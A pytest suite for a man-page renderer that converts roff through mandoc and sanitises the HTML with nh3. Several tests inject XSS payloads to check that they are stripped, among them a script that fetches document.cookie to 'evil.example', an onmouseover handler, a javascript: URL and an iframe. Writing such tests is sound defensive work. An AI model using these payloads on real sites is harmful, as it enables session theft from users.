"""Tests for roff -> sanitised HTML man page rendering.

`render_manpage` is a pure function: no Django models, no database, no
knowledge of ingest. It shells out to `mandoc -T html` (injectable, so most
cases run without touching a real subprocess) and sanitises the result with
nh3, since roff sources come from files on a shared cluster and must be
treated as untrusted input.
"""

from __future__ import annotations

import shutil
import subprocess
from collections.abc import Callable

import pytest

from ilifu_catalog.software.manpages import ManpageRenderResult, render_manpage

CompletedMandoc = subprocess.CompletedProcess[str]

# A representative real mandoc -T html document, captured from running actual
# mandoc over a minimal .Dt/.Sh mdoc source. Used to test that the structural
# section headings the design renders specially survive sanitisation.
MANDOC_DOCUMENT = """<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8"/>
  <style>
    table.head, table.foot { width: 100%; }
  </style>
  <title>TESTPKG(1)</title>
</head>
<body>
<table class="head">
  <tr>
    <td class="head-ltitle">TESTPKG(1)</td>
    <td class="head-vol">General Commands Manual</td>
    <td class="head-rtitle">TESTPKG(1)</td>
  </tr>
</table>
<div class="manual-text">
<section class="Sh">
<h1 class="Sh" id="NAME"><a class="permalink" href="#NAME">NAME</a></h1>
<p class="Pp"><code class="Nm">testpkg</code> — <span class="Nd">a fake tool for testing</span></p>
</section>
<section class="Sh">
<h1 class="Sh" id="SYNOPSIS"><a class="permalink" href="#SYNOPSIS">SYNOPSIS</a></h1>
<table class="Nm">
  <tr>
    <td><code class="Nm">testpkg</code></td>
    <td>[<code class="Fl">-v</code>] <var class="Ar">file</var></td>
  </tr>
</table>
</section>
<section class="Sh">
<h1 class="Sh" id="DESCRIPTION"><a class="permalink" href="#DESCRIPTION">DESCRIPTION</a></h1>
<p class="Pp">The <code class="Nm">testpkg</code> utility does a thing.</p>
</section>
<section class="Sh">
<h1 class="Sh" id="OPTIONS"><a class="permalink" href="#OPTIONS">OPTIONS</a></h1>
<dl class="Bl-tag">
  <dt id="v"><a class="permalink" href="#v"><code class="Fl">-v</code></a></dt>
  <dd>Verbose output.</dd>
</dl>
</section>
<section class="Sh">
<h1 class="Sh" id="SEE_ALSO"><a class="permalink" href="#SEE_ALSO">SEE ALSO</a></h1>
<p class="Pp"><a class="Xr">otherpkg(1)</a></p>
</section>
</div>
<table class="foot">
  <tr>
    <td class="foot-date">July 28, 2026</td>
    <td class="foot-os">Debian</td>
  </tr>
</table>
</body>
</html>
"""

RAW_ROFF_SOURCE = """.Dd July 28, 2026
.Dt TESTPKG 1
.Os
.Sh NAME
.Nm testpkg
.Nd a fake tool for testing
.Sh DESCRIPTION
The
.Nm
utility does a thing.
"""


def _fake_runner(completed: CompletedMandoc) -> Callable[[str, float], CompletedMandoc]:
    """Build a fake mandoc runner that ignores its arguments and returns `completed`."""

    def run_mandoc(roff_source: str, timeout_seconds: float) -> CompletedMandoc:
        return completed

    return run_mandoc


def _completed(returncode: int = 0, stdout: str = '', stderr: str = '') -> CompletedMandoc:
    return subprocess.CompletedProcess(
        args=('mandoc', '-T', 'html'), returncode=returncode, stdout=stdout, stderr=stderr
    )


def test_should_return_sanitised_html_when_mandoc_succeeds() -> None:
    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=MANDOC_DOCUMENT))
    )

    assert result.ok
    assert result.error is None
    assert result.html is not None
    for heading in ('NAME', 'SYNOPSIS', 'DESCRIPTION', 'OPTIONS', 'SEE ALSO'):
        assert heading in result.html


def test_should_exclude_the_surrounding_document_when_mandoc_succeeds() -> None:
    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=MANDOC_DOCUMENT))
    )

    assert result.html is not None
    assert '<html' not in result.html
    assert '<head' not in result.html
    assert '<title' not in result.html
    assert '<style' not in result.html


def test_should_report_failure_when_mandoc_exits_non_zero() -> None:
    result = render_manpage(
        RAW_ROFF_SOURCE,
        run_mandoc=_fake_runner(_completed(returncode=1, stderr='mandoc: bad input on line 3')),
    )

    assert not result.ok
    assert result.html is None
    assert result.error is not None
    assert 'status 1' in result.error
    assert 'bad input on line 3' in result.error


def test_should_report_failure_when_mandoc_produces_empty_output() -> None:
    result = render_manpage(RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout='')))

    assert not result.ok
    assert result.html is None
    assert result.error is not None
    assert 'empty' in result.error


def test_should_report_failure_when_mandoc_produces_only_whitespace() -> None:
    result = render_manpage(RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout='   \n\t')))

    assert not result.ok
    assert result.error is not None
    assert 'empty' in result.error


def test_should_report_failure_when_mandoc_times_out() -> None:
    def run_mandoc(roff_source: str, timeout_seconds: float) -> CompletedMandoc:
        raise subprocess.TimeoutExpired(cmd=('mandoc', '-T', 'html'), timeout=timeout_seconds)

    result = render_manpage(RAW_ROFF_SOURCE, run_mandoc=run_mandoc, timeout_seconds=5.0)

    assert not result.ok
    assert result.html is None
    assert result.error is not None
    assert 'timed out' in result.error
    assert '5.0' in result.error


def test_should_report_failure_when_mandoc_executable_is_missing() -> None:
    def run_mandoc(roff_source: str, timeout_seconds: float) -> CompletedMandoc:
        raise FileNotFoundError('mandoc')

    result = render_manpage(RAW_ROFF_SOURCE, run_mandoc=run_mandoc)

    assert not result.ok
    assert result.html is None
    assert result.error is not None
    assert 'mandoc' in result.error


def test_should_neutralise_script_tags_when_roff_renders_hostile_markup() -> None:
    hostile_document = MANDOC_DOCUMENT.replace(
        '<p class="Pp">The <code class="Nm">testpkg</code> utility does a thing.</p>',
        '<p class="Pp">The utility does a thing.'
        '<script>fetch("https://evil.example/steal?c=" + document.cookie)</script></p>',
    )

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=hostile_document))
    )

    assert result.ok
    assert result.html is not None
    assert '<script' not in result.html
    assert 'evil.example' not in result.html
    # The rest of the legitimate content around the injected script survives.
    assert 'utility does a thing' in result.html
    assert 'NAME' in result.html


def test_should_strip_style_tags_and_their_content_when_present() -> None:
    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=MANDOC_DOCUMENT))
    )

    assert result.html is not None
    assert 'table.head' not in result.html
    assert '<style' not in result.html


def test_should_strip_event_handler_attributes_when_present() -> None:
    hostile_document = MANDOC_DOCUMENT.replace(
        '<h1 class="Sh" id="NAME">',
        '<h1 class="Sh" id="NAME" onmouseover="alert(document.cookie)">',
    )

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=hostile_document))
    )

    assert result.html is not None
    assert 'onmouseover' not in result.html
    assert 'alert(' not in result.html


def test_should_strip_javascript_urls_when_present() -> None:
    hostile_document = MANDOC_DOCUMENT.replace(
        '<a class="Xr">otherpkg(1)</a>',
        '<a class="Xr" href="javascript:alert(document.cookie)">otherpkg(1)</a>',
    )

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=hostile_document))
    )

    assert result.html is not None
    assert 'javascript:' not in result.html


def test_should_strip_iframe_tags_when_present() -> None:
    hostile_document = MANDOC_DOCUMENT.replace(
        '</section>\n</div>',
        '<iframe src="https://evil.example"></iframe></section>\n</div>',
    )

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=hostile_document))
    )

    assert result.html is not None
    assert '<iframe' not in result.html
    assert 'evil.example' not in result.html


def test_should_report_failure_when_sanitised_output_is_entirely_stripped() -> None:
    only_script_document = (
        '<!DOCTYPE html><html><head></head>'
        '<body><script>alert(document.cookie)</script></body></html>'
    )

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=only_script_document))
    )

    assert not result.ok
    assert result.html is None
    assert result.error is not None
    assert 'empty' in result.error


def test_should_extract_the_whole_output_when_no_closing_body_tag_is_present() -> None:
    unterminated_document = '<html><body><h1>NAME</h1><p>testpkg</p>'

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=unterminated_document))
    )

    assert result.ok
    assert result.html is not None
    assert 'NAME' in result.html
    assert 'testpkg' in result.html


def test_should_use_the_whole_output_when_no_body_tag_is_present_at_all() -> None:
    bodyless_fragment = '<h1>NAME</h1><p>testpkg</p>'

    result = render_manpage(
        RAW_ROFF_SOURCE, run_mandoc=_fake_runner(_completed(stdout=bodyless_fragment))
    )

    assert result.ok
    assert result.html is not None
    assert 'NAME' in result.html
    assert 'testpkg' in result.html


def test_should_invoke_mandoc_with_the_html_output_flag_when_no_runner_is_injected(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    captured_kwargs: dict[str, object] = {}

    def fake_subprocess_run(*args: object, **kwargs: object) -> CompletedMandoc:
        captured_kwargs['args'] = args
        captured_kwargs['kwargs'] = kwargs
        return _completed(stdout=MANDOC_DOCUMENT)

    monkeypatch.setattr(subprocess, 'run', fake_subprocess_run)

    result = render_manpage(RAW_ROFF_SOURCE)

    assert result.ok
    assert captured_kwargs['args'] == (('mandoc', '-T', 'html'),)
    called_kwargs = captured_kwargs['kwargs']
    assert isinstance(called_kwargs, dict)
    assert called_kwargs['input'] == RAW_ROFF_SOURCE
    assert called_kwargs['capture_output'] is True
    assert called_kwargs['text'] is True
    assert called_kwargs['check'] is False


def test_should_construct_a_result_marked_ok_only_when_error_is_none() -> None:
    assert ManpageRenderResult(html='<p>hi</p>', error=None).ok
    assert not ManpageRenderResult(html=None, error='boom').ok


@pytest.mark.skipif(shutil.which('mandoc') is None, reason='mandoc is not installed on this host')
def test_should_render_real_mandoc_output_end_to_end() -> None:
    """The one test that exercises the real `mandoc` binary, not a fake.

    Everything else in this module fakes the subprocess boundary so the suite
    never shells out on every case, but a renderer that only ever sees a fake
    is not actually tested against the tool it wraps. This runs unconditionally
    in CI/Docker, where mandoc is installed, and skips gracefully wherever it
    is not (e.g. a contributor's machine without the package installed).
    """
    result = render_manpage(RAW_ROFF_SOURCE)

    assert result.ok, result.error
    assert result.html is not None
    assert 'NAME' in result.html
    assert 'DESCRIPTION' in result.html
    assert 'testpkg' in result.html
    assert '<script' not in result.html
    assert '<html' not in result.html
